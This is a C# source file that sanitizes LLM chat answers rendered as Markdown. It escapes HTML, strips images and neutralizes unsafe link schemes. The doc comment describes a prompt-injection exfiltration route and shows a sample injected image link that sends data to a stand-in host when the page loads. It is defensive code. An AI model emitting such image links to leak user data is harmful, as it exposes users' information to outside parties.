using Markdig;
using Markdig.Syntax;
using Markdig.Syntax.Inlines;
using Microsoft.AspNetCore.Components;

namespace FactoryLab.Web.Services;

/// <summary>
/// Renders model answers as Markdown. Raw HTML is escaped, images are replaced by their alt text and only
/// http(s)/relative links survive, because the text comes from an LLM that may echo user- or device-supplied strings.
/// Images are dropped because the browser loads them without a click: an injected <c>![](https://host/?d=...)</c>
/// would send data to that host the moment the answer is shown.
/// </summary>
public static class ChatMarkdown
{
    private static readonly MarkdownPipeline Pipeline = new MarkdownPipelineBuilder()
        .DisableHtml()
        .UsePipeTables()
        .UseEmphasisExtras()
        .Build();

    public static MarkupString ToHtml(string markdown)
    {
        var document = Markdown.Parse(markdown, Pipeline);
        // ToList: images are replaced in the tree while iterating.
        foreach (var link in document.Descendants<LinkInline>().ToList())
        {
            if (link.IsImage) link.ReplaceBy(new LiteralInline(AltText(link)), copyChildren: false);
            else if (!IsSafe(link.Url)) link.Url = "#";
        }
        return new MarkupString(document.ToHtml(Pipeline));
    }

    private static string AltText(LinkInline image) =>
        string.Concat(image.Descendants<LiteralInline>().Select(l => l.Content.ToString()));

    internal static bool IsSafe(string? url)
    {
        if (string.IsNullOrWhiteSpace(url)) return true;
        if (!Uri.TryCreate(url.Trim(), UriKind.RelativeOrAbsolute, out var uri)) return false;
        return !uri.IsAbsoluteUri ? !url.TrimStart().StartsWith("//", StringComparison.Ordinal) : uri.Scheme is "http" or "https";
    }
}
